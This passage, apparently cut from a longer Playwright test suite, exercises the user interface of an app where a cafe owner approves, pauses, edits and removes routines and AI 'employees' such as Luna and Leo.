  for (const [suffix, decision, outcome] of [["accepted", "Add", "Your recurring routine is active."],
      ["declined", "Decline", "No recurring routine was created."]]) {
    const name = "Fixture approved routine " + suffix;
    const composer = page.getByRole("textbox", { name: "Message Luna" });
    await composer.fill("Fixture propose recurring routine " + suffix);
    await page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ }).click();
    await expect(page.getByRole("button", { name: "Add it", exact: true })).toBeVisible({ timeout: 20_000 });
    await expect(page.getByRole("button", { name: "Decline", exact: true })).toBeVisible();
    // One card: the routine's name, its schedule in words, and what it will do.
    const card = await ownerCard(page, name);
    await expect(card).toContainText(/Mondays at 9:00\sAM P[SD]T/);
    await expect(card).toContainText("Review delivery receipts every Monday.");
    await capture(page, "routine-open-" + suffix, testInfo);
    await work();
    await expect(page.locator("section[aria-label='Regular work'] .lrow", { hasText: name })).toHaveCount(0);
    await openConversation();
    await page.reload();
    const receipt = page.waitForResponse(r => r.url().endsWith("/approvals") && r.request().method() === "POST");
    await page.getByRole("button", { name: decision === "Add" ? "Add it" : decision, exact: true }).click({ timeout: 20_000 });
    expect((await receipt).status()).toBe(200);
    await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText(outcome, { timeout: 20_000 });
    // Answered, it stays in view with what the owner decided.
    await expect(await ownerCard(page, name)).toContainText(decision === "Add" ? "Routine added" : "Routine declined");
    await capture(page, "routine-settled-" + suffix, testInfo);
    await work();
    await expect(page.locator("section[aria-label='Regular work'] .lrow", { hasText: name })).toHaveCount(decision === "Add" ? 1 : 0);
    await openConversation();
  }
  // Retire only the synthetic routine created by this journey; never remove
  // the shared Morning trading check used by later employee-pause coverage.
  await work();
  const row = page.locator("section[aria-label='Regular work'] .lrow", { hasText: "Fixture approved routine accepted" });
  await row.click();
  const panel = page.locator("aside.panel");
  const instructions = panel.getByRole("textbox", { name: "Instructions for this routine" });
  const updated = "Review delivery receipts and verify quantities every Monday.";
  await instructions.fill(updated);
  const editHold = await holdNextRequest(page, "**/api/workforce*", request => request.method() === "GET");
  try {
    await panel.getByRole("button", { name: "Save instructions" }).click();
    await editHold.started;
    await expect(panel.getByRole("button", { name: "Save instructions" })).toBeDisabled({ timeout: 1500 });
    await expect(page.locator(".toast")).toContainText("Instructions saved");
  } finally {
    editHold.release();
    await editHold.unroute();
  }
  await page.reload();
  await row.click();
  await expect(instructions).toHaveValue(updated);
  await panel.getByRole("button", { name: "Delete", exact: true }).click();
  const deleteHold = await holdNextRequest(page, "**/api/workforce*", request => request.method() === "GET");
  try {
    await panel.getByRole("button", { name: "Delete routine", exact: true }).click();
    await deleteHold.started;
    await expect(row).toHaveCount(0, { timeout: 1500 });
    await expect(panel).toHaveCount(0);
    await expect(page.locator(".toast")).toContainText("Routine deleted");
  } finally {
    deleteHold.release();
    await deleteHold.unroute();
  }
  await page.reload();
  await expect(page.locator("section[aria-label='Regular work'] .lrow", { hasText: "Morning trading check" })).toBeVisible();
  await expect(row).toHaveCount(0);
});

test("what an employee plans to do once shows as a chore, never as a card to approve", async ({ page, request }, testInfo) => {
  const login = await request.post(process.env.OWNER_APP_SUPABASE + "/auth/v1/token?grant_type=password", { data: { email: ownerEmail, password: ownerPassword } });
  const { access_token: bearer } = await login.json();
  const { employees } = await (await request.get(url() + "/api/workforce", { headers: { Authorization: "Bearer " + bearer } })).json();
  const luna = employees.find(e => e.name === "Luna"), leo = employees.find(e => e.name === "Leo");
  // An earlier journey pauses Luna, and an employee's follow-ups stay paused after that.
  const authorized = { Authorization: "Bearer " + bearer }, routines = url() + "/api/workforce/" + luna.id + "/routines";
  for (const routine of (await (await request.get(routines, { headers: authorized })).json()).routines.filter(r => r.status === "paused"))
    expect((await request.patch(routines + "/" + routine.id, { headers: authorized, data: { operation: "resume" } })).ok()).toBe(true);
  // The page's own read, with what two employees noted for themselves added. The database test covers which entries those are.
  await page.route("**/cafe-knowledge?brief=1", async route => {
    const response = await route.fetch(), brief = await response.json(), at = new Date(Date.now() - 86_400_000).toISOString();
    await route.fulfill({ response, json: { ...brief, chores: [{ id: crypto.randomUUID(), employeeId: luna.id, title: "Weekend roster recheck", at },
      { id: crypto.randomUUID(), employeeId: leo.id, title: "Keep the deposit question open until the bank record arrives and the drawer count is confirmed", at }] } });
  });
  await signIn(page);
  await page.goto(url() + "/#work");
  const chores = page.locator("section[aria-label='Chores']"), regular = page.locator("section[aria-label='Regular work']");
  await expect(chores.locator(".lrow b")).toHaveText(["Recheck Saturday evening cover", "Weekend roster recheck", "Keep the deposit question open until the bank record arrives and the drawer count is confirmed"], { timeout: 20_000 });
  await expect(chores.locator(".lrow").first()).toContainText(/Once, /);
  await expect(regular).toContainText("Weekly owner briefing");
  await expect(regular).not.toContainText("Recheck Saturday evening cover");
  await expect(chores.getByRole("button", { name: /Approve|Decline/ })).toHaveCount(0);
  await expect(page.locator(".decision", { hasText: /roster recheck|deposit question/ })).toHaveCount(0);
  await noHorizontalScroll(page);
  await chores.scrollIntoViewIfNeeded();
  await capture(page, "work-chores", testInfo);
  // The same list on the employee's page, beside Routines.
  await page.goto(url() + "/#employee-" + luna.id);
  await expect(page.locator(".g-row", { hasText: "Chores" }).locator(".vt")).toHaveText("2", { timeout: 20_000 });
  await page.locator(".g-row", { hasText: "Routines" }).scrollIntoViewIfNeeded();
  await capture(page, "employee-chores-row", testInfo);
  await page.locator(".g-row", { hasText: "Routines" }).click();
  await expect(page.locator(".lrow b", { hasText: "Weekly owner briefing" })).toBeVisible();
  await expect(page.locator(".lrow b", { hasText: /Recheck Saturday|roster recheck/ })).toHaveCount(0);
  await page.goBack();
  await page.locator(".g-row", { hasText: "Chores" }).click();
  await expect(page.getByRole("heading", { name: "Chores" })).toBeVisible();
  await expect(page.locator(".lrow b")).toHaveText(["Recheck Saturday evening cover", "Weekend roster recheck"]);
  await noHorizontalScroll(page);
  await capture(page, "employee-chores", testInfo);
  // A scheduled one opens where it can be paused or removed.
  await page.locator(".lrow", { hasText: "Recheck Saturday evening cover" }).click();
  await expect(page.locator("aside.panel")).toContainText("Chore");
  await expect(page.locator("aside.panel").getByRole("button", { name: "Pause", exact: true })).toBeVisible();
  // One the AI service turned away is never called done. The reliability test covers how the app knows.
  await page.route("**/api/workforce/*/routines/*", async route => {
    const response = await route.fetch(), detail = await response.json();
    await route.fulfill({ response, json: { ...detail, latestDelivery: { ...detail.latestDelivery, refused: { again: true } } } });
  });
  await page.locator("aside.panel").getByRole("button", { name: "Check latest delivery" }).click();
  await expect(page.locator("aside.panel")).toContainText(/Didn’t run\. It was due .* Luna gets it again after their next finished work\./);
  await expect(page.locator("aside.panel")).not.toContainText("Delivered");
  await capture(page, "chore-did-not-run", testInfo);
});

test("Work says how each job ended and why, and Team keeps could run, finished and worked apart", async ({ page, request }, testInfo) => {
  const login = await request.post(process.env.OWNER_APP_SUPABASE + "/auth/v1/token?grant_type=password", { data: { email: ownerEmail, password: ownerPassword } });
  const { access_token: bearer } = await login.json();
  const { employees } = await (await request.get(url() + "/api/workforce", { headers: { Authorization: "Bearer " + bearer } })).json();
  const alex = employees.find(e => e.name === "Alex"), card = "AICAFE:feature-of-the-week";
  // The page's own read, with jobs added. The database tests cover how each of them comes to be.
  await page.route("**/cafe-knowledge?brief=1", async route => {
    const response = await route.fetch(), brief = await response.json(), at = new Date(Date.now() - 3 * 3_600_000).toISOString(), day = at.slice(0, 10);
    const job = (title, state, words, more = {}) => ({ id: crypto.randomUUID(), employeeId: alex.id, title, state, words, at, day, sessions: [], ...more });
    await route.fulfill({ response, json: { ...brief, jobs: [job("Feature of the week", "open", "Waiting for its result on Thu, Jan 14", { result: "Posted the pistachio latte.", responsibility: card }),
      job("Reply to the review from Sunday", "open", "Blocked · A new Google sign-in"), job("Daily work", "missed", "Refused by the AI service · The AI service turned it away."),
      job("Feature of the week", "over", "Done", { result: "Posted the date cake. Units sold of the item: 42 units in 7 days. The 4 times 7 days before: 35 units on average.", responsibility: card })],
      measures: [{ employeeId: alex.id, ran: [22, 28], finished: [14, 16], worked: [2, 3] }],
      methods: [{ id: crypto.randomUUID(), employeeId: alex.id, title: "One item, one photo", level: "mixed", met: 2, missed: 1 }, { id: crypto.randomUUID(), employeeId: alex.id, title: "Ask for the photo on Friday", level: "untested", met: 0, missed: 0 }] } });
  });
  await signIn(page);
  await page.goto(url() + "/#work");
  const open = page.locator("section[aria-label='Waiting or blocked']"), missed = page.locator("section[aria-label=\"Didn't run or finish\"]");
  await expect(open.locator(".lrow small")).toHaveText(["Waiting for its result on Thu, Jan 14 · Posted the pistachio latte.", "Blocked · A new Google sign-in"], { timeout: 20_000 });
  await expect(missed.locator(".lrow")).toHaveCount(1);
  await expect(missed).toContainText("Refused by the AI service");
  await noHorizontalScroll(page);
  await open.scrollIntoViewIfNeeded();
  await capture(page, "work-jobs", testInfo);
  await page.goto(url() + "/#employee-" + alex.id);
  const measures = page.locator(".g-row", { hasText: "Could run" });
  await expect(measures).toContainText("22 of 28", { timeout: 20_000 });
  await expect(page.locator(".g-row", { hasText: "Work Alex could act on" })).toContainText("14 of 16");
  await expect(page.locator(".g-row", { hasText: "Results that were better" })).toContainText("2 of 3");
  await measures.scrollIntoViewIfNeeded();
  await noHorizontalScroll(page);
  await capture(page, "employee-measures", testInfo);
  await page.locator(".g-row", { hasText: "Ways of working" }).click();
  await expect(page.locator(".g-row", { hasText: "One item, one photo" })).toContainText("Mixed · worked 2 of 3");
  await expect(page.locator(".g-row", { hasText: "Ask for the photo on Friday" })).toContainText("Untested");
  await capture(page, "employee-methods", testInfo);
  await page.goto(url() + "/#employee-" + alex.id + "/" + card);
  await expect(page.getByText("Every week. Units sold of the item for 7 days after, compared with the 4 times 7 days before.")).toBeVisible({ timeout: 20_000 });
  await expect(page.getByText(/Posted the date cake\. Units sold of the item: 42 units/)).toBeVisible();
  await page.getByText("Lately", { exact: true }).scrollIntoViewIfNeeded();
  await noHorizontalScroll(page);
  await capture(page, "responsibility-lately", testInfo);
});

test("a suggestion on Home starts a conversation with its prompt", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.getByRole("button", { name: "What needs me?" }).click();
  await expect(page.locator(".title-pill")).toBeVisible({ timeout: 20_000 });
  await expect(page.locator("[data-slot=aui_user-message-root]").first()).toContainText("What needs my attention right now?");
});

test("an @-mention inserts the colleague as a directive and arrives as a chip", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  // Use an isolated idle draft. Earlier journeys deliberately leave the seeded
  // Saturday thread running; Assistant UI correctly disables Send during that turn.
  await page.getByRole("button", { name: /Choose who to ask/ }).click();
  await page.getByRole("menuitemradio", { name: /Luna/ }).click();
  await expect(page.getByRole("menu", { name: "Choose who to ask" })).toBeHidden();
  const composer = page.getByRole("textbox", { name: /Message Luna/ });
  await composer.fill("Please check with @ma");
  await page.getByRole("option", { name: /Maya/ }).first().click();
  await expect(composer).toHaveValue(/:coworker\[Maya\]\{name=[0-9a-f-]{36}\}/);
  await composer.press("End");
  // The native directive formatter already inserts the separating space.
  await composer.pressSequentially("whether oat milk is low");
  await expect(page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true })).toBeEnabled();
  const created = page.waitForResponse(response =>
    response.request().method() === "POST" &&
    response.url().includes("/conversations") &&
    (response.request().postData() ?? "").includes("oat milk is low"));
  await composer.press("Enter");
  expect((await created).ok()).toBe(true);
  const sent = page.locator("[data-slot=aui_user-message-root]").filter({ hasText: "whether oat milk is low" }).last();
  await expect(sent.locator('[data-slot="directive-text-chip"]')).toContainText("Maya", { timeout: 15_000 });
  await expect(sent).toContainText("whether oat milk is low");
});

test("starts a new conversation from home with a chosen employee", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.getByRole("button", { name: /Choose who to ask/ }).click();
  await page.getByRole("menuitemradio", { name: /Maya/ }).click();
  // Wait for Radix menu closure and target the chosen composer, not a
  // page-global keyboard event while the trigger may recover focus.
  await expect(page.getByRole("menu", { name: "Choose who to ask" })).toBeHidden();
  const composer = page.getByRole("textbox", { name: /Message Maya/ });
  const prompt = "Which supplier deliveries are due this week?";
  await composer.fill(prompt);
  await expect(composer).toHaveValue(prompt);
  await expect(page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true })).toBeEnabled();
  await composer.focus();
  await expect(composer).toBeFocused();
  await page.evaluate(() => { window.__firstComposer = document.querySelector(".aui-composer-root"); window.__firstThread = document.querySelector(".thread-root"); });
  const [creation] = await Promise.all([
    page.waitForResponse(response => response.request().method() === "POST" &&
      /\/api\/workforce\/[^/]+\/conversations$/.test(new URL(response.url()).pathname), { timeout: 20_000 }),
    composer.press("Enter"),
  ]);
  expect(JSON.stringify(creation.request().postDataJSON())).toContain(prompt);
  expect(creation.ok(), "chosen employee conversation creation HTTP status " + creation.status()).toBe(true);
  await expect(page).toHaveURL(/#thread-/);
  await expect(page.locator(".title-pill")).toContainText("Maya", { timeout: 20_000 });
  await expect(page.locator("[data-slot=aui_user-message-root]").first()).toContainText("supplier deliveries");
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("I've started on this", { timeout: 20_000 });
  await expect(page.locator(".conv-item", { hasText: "Which supplier deliveries" })).toBeVisible();
  expect(await page.evaluate(() => window.__firstComposer === document.querySelector(".aui-composer-root") && window.__firstThread === document.querySelector(".thread-root"))).toBe(true);
});

test("approves an edited draft and opens a document beside the conversation", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.goto(url() + "/#work");
  const needs = page.locator("section[aria-label='Needs you'] :is(.decision:visible,.lrow)");
  await expect(needs.first()).toBeVisible();
  const before = await needs.count();
  await openNeed(page, "Send this email to Coastline Dairy");
  // It opens in place, on Work itself, and is answered there. Maya asks before sending: the email is in the question, and the owner can add changes in their own words.
  const draft = questionCard(page, "Send this email to Coastline Dairy");
  await expect(draft).toContainText("Hi Jess");
  await answerQuestion(draft, { choose: "Approve and send", text: "Please ask for the credit note in writing." });
  await expect(needs).toHaveCount(before - 1);
  await page.locator(".conv-item", { hasText: "Coastline Dairy's delivery" }).click();
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("with your changes", { timeout: 15_000 });
  await ownerCard(page, "Please ask for the credit note in writing.");
  await page.locator(".rail .emp-item", { hasText: "Leo" }).click();
  await page.getByRole("button", { name: /Files/ }).click();
  await page.getByRole("button", { name: /Weekday morning review/ }).click();
  const panel = page.locator("aside.panel");
  await expect(panel.locator(".doc h1")).toHaveText("Weekday morning review");
  await expect(panel.locator("table")).toContainText("Cold brew sold out");
  await panel.getByRole("button", {name:"Edit draft"}).click();
  await panel.getByRole("textbox", {name:"Edit document draft"}).fill("# Revised draft\n\n| Item | Quantity |\n|---|---|\n| Coffee | 12 |");
  await panel.getByRole("button", {name:"Preview",exact:true}).click();
  await expect(panel.getByRole("heading",{name:"Revised draft"})).toBeVisible();
  for (const [button,ext] of [["Markdown",".md"],["Excel",".xlsx"],["CSV",".csv"]]) {
    const downloading = page.waitForEvent("download");
    await panel.getByRole("button",{name:button,exact:true}).click();
    expect((await downloading).suggestedFilename().endsWith(ext)).toBe(true);
  }
  await capture(page, "document-panel", testInfo);
  await page.keyboard.press("Escape");
  await expect(panel).toHaveCount(0);
});

test("pauses and resumes a native routine from Work without waiting for catalog refresh", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.locator(".nav-item", { hasText: "Work" }).click();
  await page.locator(".lrow", { hasText: "Morning trading check" }).click();
  const panel = page.locator("aside.panel");
  await expect(panel).toContainText("Every day at 6:40 AM");
  await expect(panel).toContainText("Leo, within their authority");
  await panel.getByRole("button", { name: "Check latest delivery" }).click();
  await expect(panel).toContainText("Delivery does not confirm work completion.");
  await panel.getByRole("button", { name: "Open receiving conversation" }).click();
  await expect(page.getByRole("log", { name: "Conversation", exact: true })).toBeVisible();
  await expect(page.getByRole("textbox", { name: "Message Leo" })).toBeVisible();
  await page.locator(".nav-item", { hasText: "Work" }).click();
  await page.locator(".lrow", { hasText: "Morning trading check" }).click();

  let releasePauseResponse;
  const pauseGate = new Promise(resolve => { releasePauseResponse = resolve; });
  let pauseReadStarted = false;
  await page.route("**/api/workforce*", async route => {
    if (!pauseReadStarted && route.request().method() === "GET") {
      pauseReadStarted = true;
      await pauseGate;
    }
    await route.continue();
  });
  const pauseRead = page.waitForResponse(response => response.request().method() === "GET" && new URL(response.url()).pathname === "/api/workforce", { timeout: 5000 });
  try {
    await panel.getByRole("button", { name: "Pause" }).click();
    await expect.poll(() => pauseReadStarted).toBe(true);
    await capture(page, "work-routine-paused-before-catalog", testInfo);
    await expect(page.locator("section[aria-label='Paused']")).toContainText("Morning trading check", { timeout: 750 });
  } finally {
    releasePauseResponse();
    await Promise.race([pauseRead.catch(() => {}), page.waitForTimeout(1500)]);
    await page.unroute("**/api/workforce*");
  }
  await expect(page.locator(".toast")).toContainText("Paused");
  await capture(page, "work-routine", testInfo);

  let releaseResumeResponse;
  const resumeGate = new Promise(resolve => { releaseResumeResponse = resolve; });
  let resumeReadStarted = false;
  await page.route("**/api/workforce*", async route => {
    if (!resumeReadStarted && route.request().method() === "GET") {
      resumeReadStarted = true;
      await resumeGate;
    }
    await route.continue();
  });
  const resumeRead = page.waitForResponse(response => response.request().method() === "GET" && new URL(response.url()).pathname === "/api/workforce", { timeout: 5000 });
  try {
    await panel.getByRole("button", { name: "Resume" }).click();
    await expect.poll(() => resumeReadStarted).toBe(true);
    await capture(page, "work-routine-resumed-before-catalog", testInfo);
    await expect(page.locator("section[aria-label='Regular work']")).toContainText("Morning trading check", { timeout: 750 });
  } finally {
    releaseResumeResponse();
    await Promise.race([resumeRead.catch(() => {}), page.waitForTimeout(1500)]);
    await page.unroute("**/api/workforce*");
  }
});

// Runs after the routine journey: pausing an employee also puts their routines on hold.
test("slash commands run owner operations from the composer", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.locator(".conv-item", { hasText: "Tuesday and Wednesday came in" }).click();
  const composer = page.getByRole("textbox", { name: /Message Leo/ });
  // Match a command by its own name: other commands mention "work" in their descriptions.
  const command = (name) => page.getByRole("option", { name: new RegExp("^/" + name + "\\b") });
  try {
    // A navigation command.
    await composer.fill("/work");
    await command("work").click();
    await expect(page.locator("section[aria-label='Regular work']")).toBeVisible();
    await expect(page.locator(".conv-item[aria-current='page']")).toHaveCount(0);
    // A command that changes the employee, which the composer then reflects.
    await page.locator(".conv-item", { hasText: "Tuesday and Wednesday came in" }).click();
    await composer.fill("/pause");
    // Hold native-independent workspace refresh to prove confirmation is
    // delivered on the mutation response, not after the catalog/history reads.
    let releaseRefresh;
    const refreshGate = new Promise(resolve => { releaseRefresh = resolve; });
    const holdRefresh = async route => {
      if (route.request().method() === "GET") await refreshGate;
      await route.continue();
    };
    await page.route("**/api/workforce*", holdRefresh);
    try {
      await command("pause").click();
      await expect(page.locator(".toast")).toContainText("Leo is paused");
      await expect(page.getByRole("textbox", { name: /Message Leo/ })).toBeDisabled();
      await expect(page.locator(".working-pill")).toHaveText("Paused");
    } finally {
      releaseRefresh();
      await page.unrouteAll({ behavior: "wait" });
    }
    await expect(page.getByRole("textbox", { name: /Message Leo/ })).toBeDisabled();
    await expect(page.locator(".title-pill .mark")).toHaveAttribute("data-state", "paused");
  } finally {
    // Leave Leo active whatever happened, so later journeys start from the same state.
    await page.locator(".rail .emp-item", { hasText: "Leo" }).click();
    const resume = page.getByRole("button", { name: /Resume Leo/ });
    if (await resume.isVisible().catch(() => false)) await resume.click();
  }
  await expect(page.locator(".toast")).toContainText("Leo resumed");
});

test("shows pause progress before acknowledgement and confirms it in one line", async ({ page }, testInfo) => {
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button", { name: "Sign in" }).click();
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".rail .emp-item", { hasText: "Luna" }).click();
  const pause = page.getByRole("button", { name: "Pause Luna", exact: true });
  const resume = page.getByRole("button", { name: "Resume Luna", exact: true });
  const message = page.locator(".profile-hero").getByRole("button", { name: "Message", exact: true });
  const toast = page.locator(".toast");
  let releasePause;
  const pauseGate = new Promise(resolve => { releasePause = resolve; });
  const path = "**/api/workforce/*/state";
  await page.route(path, async route => {
    if (route.request().method() === "POST" && route.request().postDataJSON().state === "paused") await pauseGate;
    await route.continue();
  });
  // Measure the browser's actual input event, not Playwright's click
  // auto-wait/scroll/dispatch round trip (especially slow on WebKit).
  await page.evaluate(() => {
    const markOnce = name => {
      if (!performance.getEntriesByName(name, "mark").length) performance.mark(name);
    };
    document.addEventListener("click", event => {
      if (event.target instanceof Element && event.target.closest("button")?.textContent.trim() === "Pause Luna")
        markOnce("owner-pause-click");
    }, true);
    const observer = new MutationObserver(() => {
      if (!performance.getEntriesByName("owner-pause-click", "mark").length) return;
      const status = document.querySelector(".profile-hero [role=status]");
      const control = [...document.querySelectorAll('button[aria-busy="true"]')].find(button => button.textContent.trim() === "Pausing…");
      if (status?.textContent.trim() === "Pausing…" && status.getClientRects().length && control?.getClientRects().length)
        markOnce("owner-pause-pending");
      const notification = document.querySelector(".toast");
      if (notification?.textContent.includes("Luna is paused") && notification.getClientRects().length)
        markOnce("owner-pause-toast");
    });
    observer.observe(document.body, { subtree: true, childList: true, characterData: true, attributes: true });
  });
  const providerResponse = page.waitForResponse(response => response.request().method() === "POST"
    && response.url().endsWith("/state") && response.request().postDataJSON().state === "paused", { timeout: 30000 });
  // An early assertion can fail before the response is consumed. Cleanup
  // still awaits the original promise when a click was actually dispatched.
  providerResponse.catch(() => {});
  try {
    await expect(message).toBeEnabled();
    await pause.click();
    await expect(page.locator(".profile-hero [role=status]")).toHaveText("Pausing…");
    const pendingMs = await page.evaluate(() => {
      const click = performance.getEntriesByName("owner-pause-click", "mark")[0];
      const pending = performance.getEntriesByName("owner-pause-pending", "mark")[0];
      return pending && click ? pending.startTime - click.startTime : -1;
    });
    expect(pendingMs).toBeGreaterThanOrEqual(0);
    expect(pendingMs).toBeLessThan(1500);
    const pending = page.getByRole("button", { name: "Pausing…", exact: true });
    await expect(pending).toBeDisabled();
    await expect(pending).toHaveAttribute("aria-busy", "true");
    await expect(resume).toHaveCount(0);
    await expect(toast).toHaveCount(0);

    releasePause();
    const confirmedResponse = await providerResponse;
    expect(confirmedResponse.ok()).toBe(true);
    await confirmedResponse.finished();
    await expect(toast).toContainText("Luna is paused");
    const measured = await page.evaluate(() => {
      const click = performance.getEntriesByName("owner-pause-click", "mark")[0];
      const toast = performance.getEntriesByName("owner-pause-toast", "mark")[0];
      return { clickEpoch: performance.timeOrigin + click.startTime, toastMs: toast ? toast.startTime - click.startTime : -1 };
    });
    const network = confirmedResponse.request().timing();
    const acknowledgedMs = network.responseEnd >= 0 ? network.startTime + network.responseEnd - measured.clickEpoch : null;
    expect(measured.toastMs).toBeGreaterThanOrEqual(pendingMs);
    console.log("OWNER_PAUSE_FIXTURE_TIMING", JSON.stringify({ browser: testInfo.project.name, clock: "browser-input-event",
      pendingMs: Math.round(pendingMs), acknowledgedMs: acknowledgedMs === null ? null : Math.round(acknowledgedMs), toastMs: Math.round(measured.toastMs) }));
    await expect(resume).toBeEnabled();
    await expect(resume).toHaveAttribute("aria-busy", "false");
    await expect(pending).toHaveCount(0);
    await expect(message).toBeDisabled();
    const lines = await toast.evaluate(element => {
      const range = document.createRange();
      range.selectNodeContents(element.firstElementChild);
      return range.getClientRects().length;
    });
    expect(lines).toBe(1);
    await capture(page, "pause-confirmation", testInfo);

  } finally {
    releasePause();
    await page.unrouteAll({ behavior: "wait" });
    // Route completion is not response completion. Never let a failed
    // timing assertion leave Luna paused for the later shared-fixture tests.
    const dispatched = await page.evaluate(() => performance.getEntriesByName("owner-pause-click", "mark").length > 0);
    if (dispatched) {
      const response = await providerResponse;
      expect(response.ok()).toBe(true);
      await expect(resume).toBeEnabled({ timeout: 15000 });
      await resume.click();
      await expect(pause).toBeEnabled({ timeout: 15000 });
      await expect(message).toBeEnabled();
    }
  }
});

test("adds an employee, changes their look and forgets a lesson", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await page.locator(".nav-item", { hasText: "Work" }).click();
  await page.getByRole("button", { name: "Manage team" }).click();
  await page.getByRole("button", { name: "Add employee" }).click();
  await page.fill("#new-name", "Noor");
  await page.fill("#new-role", "Inventory and waste");
  await page.fill("#new-obj", "Cut pastry waste by a third without running out before 2 PM.");
  await page.getByRole("button", { name: "Add employee" }).last().click();
  await expect(page.locator(".profile-hero h1")).toHaveText("Noor", { timeout: 20_000 });
  await page.getByRole("button", { name: "Edit" }).click();
  await page.getByRole("button", { name: "Ceramics" }).click();
  const appearanceHold = await holdNextRequest(page, "**/api/workforce*", request => request.method() === "GET");
  const appearanceRead = page.waitForResponse(response => response.request().method() === "GET" && new URL(response.url()).pathname === "/api/workforce", { timeout: 5000 });
  try {
    const appearanceStarted = Date.now();
    const appearancePatch = page.waitForResponse(response => response.request().method() === "PATCH" && response.url().includes("/appearance"), { timeout: 5000 });
    await page.getByRole("button", { name: /Storage jar/ }).click();
    await appearancePatch;
    await appearanceHold.started;
    await capture(page, "look-editor-confirmed-before-catalog", testInfo);
    await expect(page.locator(".look-prev b")).toHaveText("Storage jar", { timeout: 750 });
    await expect(page.getByText("Appearance saved",{exact:true})).toBeVisible();
    expect(Date.now() - appearanceStarted).toBeLessThan(1500);
  } finally {
    appearanceHold.release();
    await Promise.race([appearanceRead.catch(() => {}), page.waitForTimeout(1500)]);
    await appearanceHold.unroute();
  }
  await page.getByRole("button", { name: /Colour #12A5C9/i }).click();
  await expect(page.locator(".look-prev small")).toContainText("Custom colour");
  await capture(page, "look-editor", testInfo);
  // A reload keeps the owner on the screen they were editing.
  await page.reload();
  await expect(page.getByRole("heading", { name: "Name and look" })).toBeVisible();
  await expect(page.locator(".look-prev b")).toHaveText("Storage jar");

  const profileHold = await holdNextRequest(page, "**/api/workforce*", request => request.method() === "GET");
  const profileRead = page.waitForResponse(response => response.request().method() === "GET" && new URL(response.url()).pathname === "/api/workforce", { timeout: 5000 });
  try {
    await page.fill("#f-name", "Noor Inventory");
    await page.getByRole("button", { name: "Save", exact: true }).click();
    await profileHold.started;
    await capture(page, "profile-name-confirmed-before-catalog", testInfo);
    await expect(page.locator(".profile-hero h1")).toHaveText("Noor Inventory", { timeout: 750 });
  } finally {
    profileHold.release();
    await Promise.race([profileRead.catch(() => {}), page.waitForTimeout(1500)]);
    await profileHold.unroute();
  }
  await page.reload();
  await expect(page.locator(".profile-hero h1")).toHaveText("Noor Inventory");
  // Delay the already committed response, not the provider mutation. A second
  // appearance write or removal must not reach the server before projection.
  await page.getByRole("button", { name: "Edit" }).click();
  let releaseAppearance, committedAppearance;
  const responseGate = new Promise(resolve => { releaseAppearance = resolve; });
  const responseCommitted = new Promise(resolve => { committedAppearance = resolve; });
  let appearanceWrites = 0, removalWrites = 0;
  const countMutation = request => {
    if (request.method() === "DELETE" && /\/api\/workforce\/[^/]+$/.test(new URL(request.url()).pathname)) removalWrites++;
  };
  page.on("request", countMutation);
  await page.route("**/api/workforce/*/appearance", async route => {
    if (route.request().method() !== "PATCH") return route.continue();
    appearanceWrites++;
    const response = await route.fetch();
    committedAppearance(response.status());
    await responseGate;
    await route.fulfill({ response });
  });
  try {
    await page.getByRole("button", { name: /^Original colour/ }).click();
    expect(await responseCommitted).toBe(200);
    await page.getByRole("button", { name: /Colour #12A5C9/i }).click();
    await expect(page.locator(".toast")).toContainText("update is already in progress");
    expect(appearanceWrites).toBe(1);
    await page.getByRole("button", { name: "Back to Noor Inventory" }).click();
    await page.getByRole("button", { name: "Remove from team" }).click();
    await page.getByRole("button", { name: "Remove", exact: true }).click();
    await expect(page.locator(".toast")).toContainText("update is already in progress");
    expect(removalWrites).toBe(0);
  } finally {
    releaseAppearance();
    await page.unrouteAll({ behavior: "wait" });
    page.off("request", countMutation);
  }
  // A successful response releases the native lock and the same owner can retry.
  await page.getByRole("button", { name: "Edit" }).click();
  await expect(page.locator(".look-prev small")).toContainText("Original colour");
  await page.getByRole("button", { name: /Colour #12A5C9/i }).click();
  await expect(page.locator(".look-prev small")).toContainText("Custom colour");
  await page.getByRole("button", { name: "Back to Noor Inventory" }).click();
  // The failed removal may have left the confirmation visible.
  const removeFromTeam = page.getByRole("button", { name: "Remove from team" });
  if (await removeFromTeam.isVisible()) await removeFromTeam.click();
  const removalHold = await holdNextRequest(page, "**/api/workforce*", request => request.method() === "GET");
  try {
    await page.getByRole("button", { name: "Remove", exact: true }).click();
    await removalHold.started;
    await expect(page.locator(".rail .emp-item", { hasText: "Noor Inventory" })).toHaveCount(0, { timeout: 1500 });
    await expect(page.locator(".toast")).toContainText("Noor Inventory removed");
  } finally {
    removalHold.release();
    await removalHold.unroute();
  }
  await page.reload();
  await expect(page.locator(".rail .emp-item", { hasText: "Leo" })).toBeVisible();
  await expect(page.locator(".rail .emp-item", { hasText: "Noor Inventory" })).toHaveCount(0);
  await page.locator(".rail .emp-item", { hasText: "Leo" }).click();
  await page.getByRole("button", { name: /Learned from you/ }).click();
  await expect(page.locator(".g-row.static")).toHaveCount(2);
  const lessonHold = await holdNextRequest(page, "**/api/workforce*", request => request.method() === "GET");
  const lessonRead = page.waitForResponse(response => response.request().method() === "GET" && new URL(response.url()).pathname === "/api/workforce", { timeout: 5000 });
  try {
    await page.getByRole("button", { name: "Forget" }).first().click();
    await capture(page, "forget-are-you-sure", testInfo);
    await page.getByRole("alertdialog").getByRole("button", { name: "Forget", exact: true }).click();
    await lessonHold.started;
